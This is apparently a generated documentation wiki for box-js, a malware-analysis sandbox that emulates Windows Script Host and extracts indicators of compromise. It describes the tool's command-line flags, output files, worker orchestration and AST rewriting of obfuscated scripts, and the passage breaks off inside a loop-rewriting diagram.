# Page: Overview

# Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [LICENSE](LICENSE)
- [README.md](README.md)
- [package.json](package.json)
- [run.js](run.js)

</details>



`box-js` is a specialized sandbox and emulator designed for analyzing malicious JScript and JavaScript files [package.json:2-4](). By providing a controlled runtime environment, it safely executes untrusted scripts, emulates the Windows Script Host (WSH), Component Object Model (COM), Document Object Model (DOM), and network services, and extracts actionable Indicators of Compromise (IOCs) without exposing the host system [README.md:6-42]().

The analysis pipeline takes an input sample, preprocesses and rewrites the source code to neutralize anti-analysis tricks, executes it within a secure virtual machine wrapper, intercepts system calls via a comprehensive emulation layer, and serializes artifacts to disk [README.md:25-41]().

```mermaid
graph TD
    subgraph "CLI Bootstrap"
      A["run.js"] --> B["_run.js"]
    end
    subgraph "Preprocessing & Execution"
      B --> C["analyze.js"]
      C --> D["VM Execution (vm2)"]
    end
    subgraph "Emulation & Artifacts"
      D --> E["Emulated COM/DOM (emulator/)"]
      E --> F["IOC Artifacts (IOC.json, urls.json)"]
    end
    
    classDef default fill:none,stroke:#000,stroke-width:1px;
```
*Figure 1: High-level execution pipeline from CLI entry point to artifact generation.*

Sources: `package.json:2-4`, `README.md:6-42`, `run.js:1-16`

## 1.1 Getting Started & Usage

`box-js` requires Node.js (`>=6.0.0`) [package.json:32-34]() and can be installed globally via npm [README.md:8-13](). Users can analyze single JavaScript or HTA files, or perform batch processing on directories by passing paths directly to the command-line interface [README.md:23-33,55-63](). 

During execution, `box-js` creates a results directory (e.g., `sample.js.results`) containing structured analysis logs and intelligence data:
- `analysis.log`: Detailed runtime console output [README.md:33-35]().
- `IOC.json`: Recorded behaviors such as registry modifications, file writes, and network connections [README.md:41]().
- `urls.json` and `active_urls.json`: Contacted URLs and identified payload distribution points [README.md:38-39]().
- `resources.json`: Payloads and files written to disk via ADODB streams, complete with hashes and file types [README.md:40]().
- `snippets.json`: Executed code fragments and reconstructed shell commands [README.md:37]().

For details on installation, command usage, batch options, and output layouts, see [Getting Started & Usage](#1.1).

Sources: `package.json:32-34`, `README.md:8-41`, `README.md:55-63`

## 1.2 Command-Line Flags & Configuration

The behavior of `box-js` is controlled by a robust set of command-line arguments parsed via `command-line-args` [package.json:8](). Key configuration flags govern execution parameters, including logging levels (`--loglevel`) [README.md:82](), payload downloading behavior (`--download`) [README.md:85](), execution timeouts (`--timeout`) [README.md:87](), and concurrency threading (`--threads`) [README.md:83-84]().

Additionally, configuration schemas manage code rewriting intensity (`--preprocess`, `--unsafe-preprocess`) [README.md:90-93](), environment faking (`--fake-script-engine`, `--fake-cl-args`) [README.md:99-102](), and prepended boilerplate injection (`--prepended-code`) [README.md:94-98](). 

```mermaid
graph TD
    CLI["CLI Arguments"] --> Argv["argv.js Parsing"]
    Argv --> Flags["flags.json Config Schema"]
    Flags --> Run["run.js Execution Scope"]
    Flags --> Export["integrations/export/export.js"]
    
    classDef default fill:none,stroke:#000,stroke-width:1px;
```
*Figure 2: Configuration and flag parsing flow controlling execution scopes.*

For details on flag schemas, default options, and documentation generation scripts, see [Command-Line Flags & Configuration](#1.2).

Sources: `package.json:8`, `README.md:75-102`

---

## Architecture Overview & Child Pages

Beyond the high-level CLI and configuration entry points, `box-js` is structured into several core subsystems documented in the following child pages:

- **Execution Pipeline**: Details sample orchestration, worker concurrency, sample preprocessing, Abstract Syntax Tree (AST) rewriting passes, and runtime monkey-patches for Date and Function constructors.
- **Emulation Layer**: Covers the emulation of the Windows Script Host (`emulator/wscript.js`), File System Objects (`emulator/filesystem.js`), WMI recon (`emulator/wmi.js`), and network/document components.
- **Browser/HTA Boilerplate Environment**: Explains prepended DOM/window stubs and Node module overrides for analyzing browser-targeted or HTML/HTA samples.
- **Instrumentation and Artifacts**: Describes core logging utilities (`lib.js`), IOC capture mechanisms, hashing, and output file format generation.
- **Integrations, Tooling and Development**: Outlines REST API services, Docker sandboxing, third-party submission tools (`box-export`), and CI testing pipelines.
- **Glossary**: Definitions of key domain and codebase terminology.

---

# Page: Getting Started & Usage

# Getting Started & Usage

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [RELEASE_NOTES.txt](RELEASE_NOTES.txt)
- [package-lock.json](package-lock.json)
- [package.json](package.json)

</details>



## Purpose and Scope
This page covers the initial setup, Node.js engine prerequisites, installation procedures, command-line usage for single and batch sample analysis, and a detailed breakdown of the output directory layout generated by `box-js`.

---

## 1. Installation & Node.js Requirements

`box-js` requires a compatible Node.js runtime environment. According to package specifications, the minimum required Node engine version is `v6.0.0` or higher [package.json:32-34](). 

The package is distributed via npm and can be installed globally using the following command [README.md:10-14]():

```bash
npm install box-js --global
```

Upon global installation, the CLI exposes two primary binaries mapped in package configuration: `box-js` pointing to `run.js` and `box-export` pointing to `integrations/export/export.js` [package.json:45-48]().

Sources: [package.json:32-34](), [README.md:10-14](), [package.json:45-48]()

---

## 2. Running Box-JS on Files and Folders

The basic invocation of `box-js` targets an individual script file (e.g., a malicious JScript or WSH script) [README.md:25-29]():

```bash
box-js sample.js
```

### CLI Execution and Control Flow
When invoked via CLI, execution bootstraps through `run.js`, which handles task discovery, concurrent queue orchestration, and forking worker processes.

```mermaid
graph TD
    A["CLIInvocation"] -->|Executes| B["run.js"]
    B -->|DiscoversTasks| C["_run.js"]
    C -->|ForksWorker| D["analyze.js"]
    D -->|EmulatesVM| E["SandboxRuntime"]
    E -->|GeneratesArtifacts| F["ResultsDirectory"]

    subgraph "Code Entities"
    B
    C
    D
    end
```
Sources: [package.json:45-48](), [README.md:25-29]()

### Batch Execution and Threading
`box-js` supports analyzing multiple files or entire directories concurrently [README.md:55-61]():

```bash
box-js sample1.js sample2.js /var/data/mySamples
```

Batch concurrency can be controlled using the `--threads` flag [README.md:63-64]():
* Passing a positive integer limits concurrent analysis workers to that value [README.md:63-64]().
* Passing `0` removes all limits, spawning an analysis thread per CPU core to maximize throughput (note that analysis tasks are typically CPU-bound) [README.md:63-64]().

### Network Simulation & Payloads
By default, network calls to remote distribution endpoints return simulated `404` errors to trick scripts into falling back or exposing secondary behaviors [README.md:31-32](). To actually download payloads during emulation, pass the `--download` flag [README.md:31-32]():
```bash
box-js sample.js --download
```

### Boilerplate Injection
For browser-targeted or HTML/HTA samples relying on missing DOM objects (`document`, `window`, etc.), you can prepend boilerplate code using `--prepended-code` [README.md:49-54]():
```bash
box-js sample.hta --prepended-code=default
```
Sources: [README.md:25-64]()

---

## 3. Output Directory Layout

For every analyzed sample, `box-js` creates a dedicated results directory named after the sample with a `.results` suffix (e.g., `sample.js.results`) [README.md:33-33](). If the directory already exists, it automatically increments the suffix to prevent overwriting (e.g., `sample.js.1.results`) [README.md:33-33]().

```mermaid
graph LR
    A["SampleFile"] -->|Emulated| B["ResultsDirectory"]
    B --> C["analysis.log"]
    B --> D["IOC.json"]
    B --> E["urls.json"]
    B --> F["active_urls.json"]
    B --> G["resources.json"]
    B --> H["snippets.json"]
    B --> I["UUIDFiles"]

    subgraph "Artifacts"
    C
    D
    E
    F
    G
    H
    I
    end
```
Sources: [README.md:33-42]()

### Detailed Artifact Descriptions

| Artifact File | Description | Code / Log Source |
| :--- | :--- | :--- |
| `analysis.log` | Complete text log mirroring the console output during emulation. | [README.md:35-35]() |
| `IOC.json` | JSON array of identified Indicators of Compromise (registry accesses, file writes, HTTP requests, ActiveX creations). | [README.md:41-41]() |
| `urls.json` | List of all URLs contacted during the emulation lifecycle. | [README.md:38-38]() |
| `active_urls.json` | Filtered subset of `urls.json` containing URLs identified as active malware distribution points. | [README.md:39-39]() |
| `resources.json` | Metadata and hashes for ADODB streams and files written to disk. | [README.md:40-40]() |
| `snippets.json` | Log of dynamic code snippets, obfuscated eval evaluations, and shell commands executed. | [README.md:37-37]() |
| `UUID-files` | Raw binary payloads or dumped scripts saved under randomly generated UUID file names. | [README.md:36-36]() |

Sources: [README.md:33-42]()

---

# Page: Command-Line Flags & Configuration

# Command-Line Flags & Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [_run.js](_run.js)
- [argv.js](argv.js)
- [flags.json](flags.json)
- [update-docs.js](update-docs.js)

</details>



This page details the configuration architecture of `box-js`, focusing on the JSON-driven flag definitions, argument parsing logic via `command-line-args`, automated documentation maintenance, and categorical flag families that govern sample execution, rewriting, faking, and throttling.

---

## 1. `flags.json` Schema and Scopes

The `flags.json` file serves as the centralized single source of truth for all command-line options supported by `box-js` [flags.json:1-166](). It defines two distinct scopes:
- **`run` scope**: Configuration parameters used when executing, analyzing, or preprocessing local JavaScript/JScript/HTA samples [flags.json:1-166]().
- **`export` scope**: Configuration parameters used when submitting analysis results or samples to external third-party services and integrations (such as Cuckoo, Malwr, or VirusTotal) [argv.js:17]().

Each entry in these schema arrays specifies metadata utilized by both the argument parser and help text generators:
* `name`: The long-form command-line flag name (e.g., `loglevel`, `fake-download`) [flags.json:21-39]().
* `alias`: An optional single-character shorthand flag (e.g., `-h` for `help`, `-v` for `version`) [flags.json:4-14]().
* `type`: A string representation of the expected parameter type (`Boolean`, `String`, `Number`) [flags.json:6-12]().
* `description`: Documentation text explaining the flag's effect during runtime [flags.json:7]().

Sources: `[flags.json:1-166]()`, `[argv.js:15-18]()`

---

## 2. Argument Parsing and `argv.js`

Command-line argument parsing is coordinated by `argv.js`, which bridges `flags.json` definitions with the `command-line-args` library [argv.js:1-30]().

### Parsing Workflow

```mermaid
graph TD
    A["flags.json"] -->|JSON.parse| B[argv.js]
    C["process.argv"] -->|command-line-args| D[getArgs]
    B -->|transformFlag| D
    D -->|Partial Parsing| E["Parsed argv object"]
    E -->|Normalize loglevel| F["Final Configuration"]

    sub_sources[Sources: argv.js:1-46]
```

### Key Functions and Transformation Logic
1. **Type Transformation (`transformFlag`)**: Because JSON cannot store native JavaScript constructor references, `argv.js` iterates over the parsed flag definitions and converts string type declarations (`"String"`, `"Number"`, `"Boolean"`) into native JavaScript constructor functions (`String`, `Number`, `Boolean`) [argv.js:8-13]().
2. **Partial Parsing (`getArgs`)**: It invokes `command-line-args` with `{ partial: true }`, ensuring that unconsumed arguments (such as input sample file paths) do not throw unexpected parsing errors during early bootstrap phases [argv.js:19-22]().
3. **Log Level Normalization**: The parser normalizes logging aliases, mapping `"verbose"` to `"verb"` and `"warning"` to `"warn"` to maintain internal logging compatibility [argv.js:24-26]().
4. **Validation**: The script aggregates all unique run and export flags, checks for unknown arguments matching flag syntax patterns (`isFlag`), and throws descriptive errors if unrecognized options are supplied [argv.js:31-40]().

Sources: `[argv.js:1-46]()`

---

## 3. Key Flag Families

The configuration flags are categorized into several functional families that control the environment during emulation.

### Rewriting Flags
Control how source code is preprocessed, sanitized, and transformed before VM execution:
* `--preprocess` / `--unsafe-preprocess`: Enables AST transformation passes to make heavily obfuscated or compressed scripts readable [flags.json:56-64]().
* `--no-rewrite`: Bypasses all AST rewriting passes except for conditional compilation (`@cc_on`) support [flags.json:116-119]().
* `--no-catch-rewrite`, `--no-cc_on-rewrite`, `--no-eval-rewrite`: Disables specific AST rewriting patches [flags.json:121-135]().
* `--function-rewrite`, `--no-rewrite-prototype`: Controls function wrapping and prototype hoisting behavior [flags.json:151-164]().

### Faking Flags
Configure emulated OS environment details, script engine identities, and stubs to bypass anti-analysis checks:
* `--fake-script-engine`: Reports a specific engine name in `WScript.FullName` and `WScript.Name` (e.g., `cscript.exe`, `wscript.exe`, `node`) [flags.json:71-74]().
* `--fake-cl-args`: Supplies comma-separated command-line arguments to the script [flags.json:76-79]().
* `--fake-sample-name`: Sets a custom fake file path for the executing sample [flags.json:81-84]().
* `--fake-language`, `--fake-domain`: Mocks OS language codes and Active Directory user domains [flags.json:86-94]().
* `--fake-download`: Simulates successful HTTP requests by returning dummy payloads [flags.json:96-99]().
* `--fake-reg-read`: Returns mock values for unknown registry keys and environment variables [flags.json:101-104]().

### Throttling & Resource Control Flags
Manage concurrency, execution limits, and process behavior:
* `--threads`: Sets worker concurrency when executing in batch mode against a directory of samples (`0` for unlimited, defaults to CPU core count) [flags.json:31-34]().
* `--timeout`: Terminates sample execution after a specified number of seconds (default `10`) [flags.json:46-49]().
* `--no-kill`: Prevents application termination when runtime errors occur [flags.json:106-109]().

### Execution Control & Output Flags
* `--debug`: Forces the runner to exit immediately upon emulation errors, even in batch mode [flags.json:21-24]().
* `--loglevel`: Sets output verbosity (`debug`, `verbose`, `info`, `warning`, `error`) [flags.json:26-29]().
* `--output-dir`: Specifies the target directory for `.results` artifact generation [flags.json:51-54]().
* `--no-echo`: Suppresses console output when scripts print data [flags.json:111-114]().

```mermaid
graph TD
    CLI["CLI Arguments"] -->|Parsed by| AV["argv.js"]
    AV -->|Run Scope| RF[Rewriting Family]
    AV -->|Run Scope| FF[Faking Family]
    AV -->|Run Scope| TF[Throttling Family]
    AV -->|Run Scope| EF[Execution & Output Family]

    RF -->|Controls AST| RW["Loop/Eval/Catch Rewriters"]
    FF -->|Mocks OS/COM| WSH["WScript/Registry/WMI Stubs"]
    TF -->|Limits VM| TIM["Timeout & Queue Concurrency"]
    EF -->|Manages I/O| LOG["Logging & .results Output"]

    sub_sources[Sources: flags.json:1-166, argv.js:1-46]
```

Sources: `[flags.json:1-166]()`, `[argv.js:1-46]()`

---

## 4. Documentation Generation via `update-docs.js`

To ensure that the project's `README.md` stays synchronized with changes made to `flags.json`, the repository includes a documentation generator script `update-docs.js` [update-docs.js:1-21]() alongside dynamic help text rendering in `_run.js` [_run.js:28-58]().

### Implementation Details
1. **Schema Reading**: `update-docs.js` synchronously reads and parses `flags.json` [update-docs.js:3]().
2. **Column Formatting**: It extracts the run scope flags, maps them to name/description pairs, and passes them to the `columnify` formatting library with a maximum width constraint of 80 characters [update-docs.js:4-15]().
3. **Indentation & Replacement**: The formatted table is indented with four spaces and injected into `README.md` between the `<!--START_FLAGS-->` and `<!--END_FLAGS-->` HTML comment markers [update-docs.js:16-21]().
4. **CLI Help Output**: Similarly, when users run `box-js --help` or invoke the CLI with no arguments, `_run.js` formats `flags.json` definitions dynamically to print usage instructions to standard output [_run.js:28-58]().

Sources: `[update-docs.js:1-21]()`, `[_run.js:28-58]()`

---

# Page: Execution Pipeline

# Execution Pipeline

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [_run.js](_run.js)
- [analyze.js](analyze.js)
- [argv.js](argv.js)
- [run.js](run.js)
- [update-docs.js](update-docs.js)

</details>



## Purpose and Scope

This page provides a high-level overview of the execution pipeline in `box-js`, tracing a sample from the initial command-line interface invocation through task orchestration, preprocessing, code rewriting, runtime patching, and execution inside the isolated virtual machine. 

For detailed technical specifications, refer to the child pages covering runner orchestration, sample preprocessing, code rewriting, and runtime patching.

***

```mermaid
graph TD
    CLI["CLI Bootstrap (`run.js`)"] --> TaskDiscovery["Task Discovery (`_run.js`)"]
    TaskDiscovery --> Queue["Concurrency Queue (`queue`)"]
    Queue --> Worker["Worker Process (`child_process.fork`)"]
    Worker --> Preprocessor["Preprocessing (`analyze.js`)"]
    Preprocessor --> Sandbox["VM Execution (`VM`)"]

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```
Sources: [`run.js:1-16`], [`_run.js:1-236`], [`analyze.js:1-48`]

***

## 2.1 CLI Runner and Worker Orchestration

The entry point for execution is `run.js`, which performs a pre-flight V8 engine check before delegating task management to `_run.js`. The runner scans targets recursively, allocates results directories (e.g., `filename.results`), and manages batch processing concurrency using a queue. Each sample is analyzed in isolation by spawning a child process via `child_process.fork()` running `analyze.js`. Worker processes communicate execution state and control signals back to the parent runner via IPC messages and process events.

For details, see [CLI Runner and Worker Orchestration](#2.1).

Sources: [`run.js:1-16`(), [`_run.js:1-236`]()

***

## 2.2 analyze.js: Sample Preprocessing and Sandbox Setup

Once a worker process executes `analyze.js`, the sample buffer undergoes character encoding detection using `jschardet` and `iconv-lite`. The script text is then sanitized, parsed into an Abstract Syntax Tree (AST), and passed through transformation pipelines. The environment constructs a secure sandbox utilizing `vm2` (or native `vm`), configuring emulated globals such as `WScript`, `ActiveXObject`, and COM class ID (CLSID mappings).

For details, see [analyze.js: Sample Preprocessing and Sandbox Setup](#2.2).

Sources: [`analyze.js:1-48`]()

***

## 2.3 Code Rewriting and AST Patches

To neutralize anti-analysis techniques and normalize malicious code structures, `box-js` applies AST rewriting passes. Modules such as `loop_rewriter.js` and `equality_rewriter.js`, alongside template modules located in `patches/`, transform complex or obfuscated constructs—including infinite loops, dynamic `eval` calls, catch clauses, and custom prototype methods—into traceable JavaScript structures.

For details, see [Code Rewriting and AST Patches](#2.3).

Sources: [`analyze.js:2-3`(), [`argv.js:1-47`]()

***

## 2.4 Runtime Patches: Date, Function and Prototypes

Before code evaluation begins within the virtual machine, runtime behavior is adjusted via monkey-patching in `patch.js` and finalization logic in `appended-code.js`. These patches intercept environment queries (such as `Date` object manipulations designed to defeat timing-based sandbox detection), override the `Function` constructor, wrap `WScript.sleep` delays, and extend `String` prototypes to capture execution artifacts.

For details, see [Runtime Patches: Date, Function and Prototypes](#2.4).

Sources: [`analyze.js:1-48`]()

***

```mermaid
graph TD
    RawBuffer["Sample Buffer (`analyze.js`)"] --> Encoding["Encoding Detection (`jschardet`/`iconv-lite`)"]
    Encoding --> Rewriter["AST Rewriters (`loop_rewriter.js`, `equality_rewriter.js`)"]
    Rewriter --> Patches["AST Patches (`patches/`)"]
    Patches --> Runtime["Runtime Monkey-Patters (`patch.js`)"]
    Runtime --> VM["Virtualized Execution (`VM` instance)"]

    classDef default fill:#fff,stroke:#000,stroke-width:1px;
```
Sources: [`analyze.js:1-48`], [`argv.js:1-47`]

***

---

# Page: CLI Runner and Worker Orchestration

# CLI Runner and Worker Orchestration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [_run.js](_run.js)
- [argv.js](argv.js)
- [run.js](run.js)
- [update-docs.js](update-docs.js)

</details>



## Purpose and Scope
This section covers the entry point, pre-flight validation, task discovery, parallel execution queuing, and child process orchestration for analyzing malware samples in `box-js`. It details how `run.js` verifies the V8 engine version, how `_run.js` discovers tasks recursively, handles results directory generation, controls concurrency via queue limits, spawns isolation workers (`analyze.js`), and manages process timeouts and Inter-Process Communication (IPC) messages.

---

## 1. V8 Pre-Flight Check and Entry Points

The runner execution starts at `run.js`, which acts as a lightweight wrapper enforcing a modern V8/Node.js environment before loading the main orchestration engine in `_run.js`.

```javascript
try {
    eval("(x, y) => [x, y]");
} catch (e) {
    console.log("You must use a recent version of V8 (at least Node 6.0).");
    process.exit(1);
}
require("./_run.js");
```
*File: [run.js:8-15]()*

The pre-flight check attempts to parse a modern JavaScript feature (arrow functions) using `eval()`. If the runtime engine fails to support this syntax, it exits cleanly with a descriptive error. Otherwise, it delegates execution directly to `_run.js`.

Sources:
- [run.js:1-15]()

---

## 2. Task Discovery and Argument Parsing

Once required by `run.js`, `_run.js` handles command-line arguments using `argv.js` and `command-line-args`. It distinguishes between configuration options and target inputs (`files` and `directories`).

```mermaid
graph TD
    A["CLI Command: box-js [flags] <targets>"] --> B["run.js: V8 Pre-flight Check"]
    B --> C["_run.js: Load argv.js"]
    C --> D["Functional Split: targets vs options"]
    D --> E["Separate Directories vs Files"]
    E --> F["walk-sync: Recursive directory traversal"]
    F --> G["Populate tasks Array of {filepath, filename}"]
    G --> H["Queue Initialization & Concurrency Setup"]

    subCode1["run.js"]:::code
    subCode2["_run.js"]:::code
    subCode3["argv.js"]:::code
    classDef code fill:none,stroke:none;
```
*Diagram: Task Discovery and Initialization Pipeline Flow*

Target discovery uses a functional array splitting method (`functionalSplit`) to sort arguments into file paths and directory paths, filtering out designated output directories (`outputDir`) [_run.js:76-102](). 

- **Files**: Mapped directly into the task queue [_run.js:104-109]().
- **Directories**: Traversed recursively using `walk-sync` to find all nested files, which are then flattened into the global `tasks` list [_run.js:111-119]().

Sources:
- [_run.js:1-125]()
- [argv.js:1-46]()

---

## 3. Results Directory Creation and Queue Concurrency

When tasks are registered, `_run.js` instantiates a concurrent queue using the `queue` module. Concurrency is configured via the `--threads` CLI flag or defaults to the host machine's logical CPU count [_run.js:129-133]().

```javascript
let directory = path.join(outputDir, filename + ".results");

// Find a suitable directory name
for (let i = 1; fs.existsSync(directory); i++)
    directory = path.join(outputDir, filename + "." + i + ".results");

if (!argv["check"]) {
    fs.mkdirSync(directory);
}
directory += "/"; // For ease of use
const worker = cp.fork(path.join(__dirname, "analyze"), [filepath, directory, ...options]);
```
*File: [_run.js:163-174]()*

For each file in the queue, a dedicated results directory is created following the convention `<filename>.results`. If a collision occurs (e.g., in repeated batch runs), it increments an index (`<filename>.<i.results>`) [_run.js:165-168](). If the `--check` flag is passed, directory creation is skipped [_run.js:169-171]().

Sources:
- [_run.js:126-160]()
- [_run.js:161-174]()

---

## 4. Child Process Forking, Timeouts, and IPC

The runner executes each sample in an isolated worker process by invoking `child_process.fork()` on `analyze.js`, passing the target file path, target results directory, and any forwarded CLI options [_run.js:173]().

```mermaid
sequenceDiagram
    participant _run as _run.js (Master)
    participant Q as queue
    participant Worker as analyze.js (Worker Process)

    _run->>Q: push(analyze task)
    Q->>_run: dequeue & execute analyze(filepath, filename, cb)
    _run->>_run: Create .results directory
    _run->>Worker: cp.fork("analyze", [filepath, directory, ...options])
    _run->>_run: Set timeout (default 10s or --timeout)
    
    Note over Worker: Runs sample analysis
    
    alt IPC Message Received
        Worker-->>_run: message: "expect-shell-error" / "no-expect-shell-error"
    end

    alt Timeout Reached
        _run->>Worker: worker.kill()
        _run->>_run: Clear timeout, invoke callback cb()
    else Normal Exit
        Worker-->>_run: exit code
        _run->>_run: Clear timeout, worker.kill(), cb()
    end
```
*Diagram: Worker Process Orchestration and IPC Event Lifecycle*

### Timeout and Error Handling
- **Timeouts**: Configured globally via `--timeout` (defaulting to 10 seconds) [_run.js:70-74](). If the analysis exceeds this limit, a timeout timer triggers `worker.kill()`, logs an obfuscation hint if appropriate, and frees the queue slot [_run.js:175-184]().
- **IPC Messages**: Workers communicate execution states back to the master process via `worker.on("message")`, handling signals such as `"expect-shell-error"` or `"no-expect-shell-error"` to adjust exit criteria [_run.js:187-196]().
- **Process Signals**: The master registers handlers for `SIGINT` and `process.on("exit")` to ensure all active worker child processes are terminated cleanly [_run.js:226-234]().

Sources:
- [_run.js:161-235]()

---

# Page: analyze.js: Sample Preprocessing and Sandbox Setup

# analyze.js: Sample Preprocessing and Sandbox Setup

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [analyze.js](analyze.js)
- [decoder.c](decoder.c)

</details>



## Purpose and Scope

This page documents `analyze.js`, the core orchestration script responsible for ingesting malicious JScript/JavaScript samples, handling character encoding detection, sanitizing code structures, executing AST rewrite passes, configuring the `vm2` or native `vm` sandbox environment, and establishing host object proxies such as `WScript` and the `ActiveXObject` factory with its associated CLSID mapping.

---

## Encoding Detection and Sample Ingestion

When an analysis is triggered, `analyze.js` reads the target sample file synchronously from disk into a raw buffer `[analyze.js:32-32]`. It then resolves the character encoding using either an explicit command-line override (`argv.encoding`) or automated heuristics provided by `jschardet` [analyze.js:34-39]. If `jschardet` fails to determine an encoding (`null`), it defaults safely to UTF-8 and emits a warning [analyze.js:40-45]. Once the encoding is established, `iconv-lite` decodes the raw buffer into a working string format `[analyze.js:48-48]`.

```mermaid
graph TD
    A["fs.readFileSync"] --> B["argv.encodingCheck"]
    B -- "Override Present" --> C["UseArgvEncoding"]
    B -- "No Override" --> D["jschardet.detect"]
    D -- "Success" --> E["iconv.decode"]
    D -- "Failure" --> F["DefaultToUTF8"]
    F --> E
```
Sources: `[analyze.js:32-48]`

---

## Preprocessing and Sanitization

Prior to AST parsing and rewriting, raw script strings undergo several sanitization passes. Single-line comments are stripped via `stripSingleLineComments()` to prevent comment-based obfuscation artifacts from interfering with tokenization `[analyze.js:75-88]`. 

Additionally, complex obfuscation patterns (such as array accessor strings or obfuscator constructs) are temporarily masked using `hideStrs()` [analyze.js:103-146]. This function tracks string literal boundaries across single quotes, double quotes, backticks, regular expressions, and nested comment blocks, replacing specific patterns with temporary placeholder variables (e.g., `HIDE_1000000`) before they undergo AST transformation `[analyze.js:103-146]`.

```mermaid
graph TD
    A["RawSampleString"] --> B["stripSingleLineComments"]
    B --> C["hideStrs"]
    C --> D["TrackStringDelimiters"]
    D --> E["MaskObfuscatedConstructs"]
    E --> F["SanitizedASTInput"]
```
Sources: `[analyze.js:75-146]`

---

## The Rewrite Pipeline

After textual sanitization, the code is processed through AST manipulation modules to normalize constructs that standard engines or static analysis might misinterpret, or to instrument infinite loops and equality checks. The pipeline leverages `acorn` for parsing the source into an Abstract Syntax Tree (AST), `loop_rewriter` for instrumenting loops, and `equality_rewriter` for normalizing comparison operators `[analyze.js:2-5]`.

Sources: `[analyze.js:1-11]`

---

## Sandbox Globals and Virtual Machine Setup

`analyze.js` instantiates an isolated execution context using `vm2` (or falls back to native Node.js `vm` depending on configuration) `[analyze.js:9-9]`. Into this sandbox, it injects emulated global objects, including standard host interfaces (`WScript`, `WScriptShell`, `WScriptNetwork`), file system handlers, and fake DOM/HTA elements constructed via `jsdom` and `xmldom` `[analyze.js:12-14]`.

```mermaid
graph TD
    A["analyze.js"] --> B["vm2.VM"]
    B --> C["WScriptGlobal"]
    B --> D["ActiveXObjectFactory"]
    B --> E["JSDOMEnvironment"]
    B --> F["FileSystemEmulation"]
```
Sources: `[analyze.js:9-14]`

---

## WScript Proxy, ActiveXObject Factory, and CLSID Mapping

To capture and emulate malicious behaviors associated with Windows Script Host (WSH), `analyze.js` configures proxy objects for `WScript` and implements an `ActiveXObject` factory. When scripts attempt to instantiate COM components via `new ActiveXObject("...")` or `WScript.CreateObject`, the factory maps the requested programmatic ID (ProgID) or Class ID (CLSID) to its corresponding emulation stub (such as `WScript.Shell`, `ADODB.Stream`, or `MSXML2.XMLHTTP`).

Sources: `[analyze.js:1-187]`

---

# Page: Code Rewriting and AST Patches

# Code Rewriting and AST Patches

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [equality_rewriter.js](equality_rewriter.js)
- [loop_rewriter.js](loop_rewriter.js)
- [patches/catch.js](patches/catch.js)
- [patches/counter_while_loop.js](patches/counter_while_loop.js)
- [patches/equality_op.js](patches/equality_op.js)
- [patches/eval.js](patches/eval.js)
- [patches/except_while_loop.js](patches/except_while_loop.js)
- [patches/index_break_statement.js](patches/index_break_statement.js)
- [patches/nothis.js](patches/nothis.js)
- [patches/prototype-plugin.js](patches/prototype-plugin.js)
- [patches/prototype.js](patches/prototype.js)
- [patches/this.js](patches/this.js)
- [patches/typeof.js](patches/typeof.js)
- [patches/v8-patch.diff](patches/v8-patch.diff)

</details>



## Purpose and Scope
This page documents the code rewriting infrastructure and Abstract Syntax Tree (AST) patch modules used by box-js during sample preprocessing (`analyze.js`). Because malicious JScript/JavaScript often utilizes non-standard syntax constructs, heavy obfuscation, infinite or anti-analysis loops, and environment checks (such as verifying the script filename), box-js parses samples into ASTs via Acorn, applies structural rewrite passes (`loop_rewriter.js`, `equality_rewriter.js`), and injects dynamic instrumentation templates (`patches/`).

---

## 1. AST Rewriting Pipeline Overview
The rewriting subsystem intercepts raw script text, parses it into an AST, traverses nodes to identify specific patterns (such as wait loops, equality checks against the script name, or non-standard JScript syntax), and transforms them into safe, observable equivalent expressions.

```mermaid
graph TD
    RawCode["Raw Script Source Code"] --> AcornParse["Acorn AST Parser & Plugins"]
    AcornParse --> LoopRewriter["loop_rewriter.js"]
    AcornParse --> EqRewriter["equality_rewriter.js"]
    LoopRewriter --> CounterLoop["patches/counter_while_loop.js"]
    LoopRewriter --> ExceptLoop["patches/except_while_loop.js"]
    EqRewriter --> EqOp["patches/equality_op.js"]
    AcornParse --> PatchTemplates["patches/ AST Templates"]
    PatchTemplates --> TypeofPatch["patches/typeof.js"]
    PatchTemplates --> CatchPatch["patches/catch.js"]
    PatchTemplates --> EvalPatch["patches/eval.js"]
    PatchTemplates --> ThisPatch["patches/this.js"]
    PatchTemplates --> ProtoPatch["patches/prototype.js"]
    LoopRewriter --> EscodegenGen["escodegen Code Generation"]
    EqRewriter --> EscodegenGen
    PatchTemplates --> EscodegenGen
    EscodegenGen --> SanitizedCode["Instrumented Output Code"]
```
*Sources: [loop_rewriter.js:1-209](), [equality_rewriter.js:1-39](), [patches/typeof.js:1-113](), [patches/catch.js:1-67]()*

---

## 2. Loop Rewriting (`loop_rewriter.js`)
Malicious scripts frequently employ busy-wait loops or exception-based control flow loops to waste sandbox execution time or evade simple linear emulators. `loop_rewriter.js` inspects `WhileStatement` AST nodes and optimizes or unwraps them.

### Key Functions and Modules
* `rewriteSimpleWaitLoop(key, val)`: Identifies simple counting loops (e.g., `while(x < y) { x = x + 1 }`) and delegates to `patches/counter_while_loop.js` [loop_rewriter.js:3-51]().
* `rewriteSimpleControlLoop(key, val)`: Detects loops containing a `try/catch` statement combined with an array method call and an incrementor, delegating to `patches/except_while_loop.js` [loop_rewriter.js:53-134]().
* `rewriteLongWhileLoop(key, val)`: Identifies infinite loops (`while(true)`) terminated by specific conditional break statements, rewriting them using `patches/index_break_statement.js` [loop_rewriter.js:136-174]().

```mermaid
graph TD
    Start["WhileStatement AST Node"] --> CheckType{"Val.type == WhileStatement?"}
    CheckType -->|Yes| CheckTest{"Test Expression Type?"}
    CheckTest -->|Binary '<' or '<='| CheckBody{"Single Statement Body?"}
    CheckBody -->|Assignment or Update| RewriteWait["rewriteSimpleWaitLoop calls patches/counter_while_loop.js"]
    CheckBody -->|Try/Catch + Update| RewriteCtrl["rewriteSimpleControlLoop calls patches/except_while_loop.js"]
    CheckType -->|while(true)| CheckBreak{"Contains Break Statement?"}
    CheckBreak -->|Yes| RewriteLong["rewriteLongWhileLoop calls patches/index_break_statement.js"]
